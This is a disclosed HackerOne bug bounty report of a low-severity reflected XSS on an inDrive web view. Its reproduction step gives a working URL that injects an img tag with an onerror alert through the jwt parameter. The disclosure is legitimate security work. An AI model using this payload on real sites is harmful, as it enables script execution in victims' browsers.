---
title: "#3 XSS on watchdocs.indriverapp.com"
type: raw-vuln-report
source: hackerone
program: indrive
platform_id: "2028265"
url: https://hackerone.com/reports/2028265
severity: low
state: closed
published: 2024-04-11
submitted: 2023-06-16
fetched_at: 2026-11-04
immutable: true
---

# #3 XSS on watchdocs.indriverapp.com

## Report Details
- **Report ID**: 2028265
- **URL**: https://hackerone.com/reports/2028265
- **State**: Closed
- **Severity**: low
- **Submitted**: 2023-06-16T01:50:00.169Z
- **Disclosed**: 2024-04-11T08:33:03.409Z

## Reporter
- **Username**: maxdha
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: indrive

## Vulnerability Information
## Summary:
Found an XSS

## Steps To Reproduce:

  1. Go to https://watchdocs.indriverapp.com/webview/v1/transport-change?phone=██████&token=█████████&service=intercity3&jwt=fw%22%3E%3Cimg%20src=fwa%20onerror=alert(1)%3E
  

## Supporting Material/References:
████

## Impact

Execute Javascript on any victim browser

## Attachments
No attachments
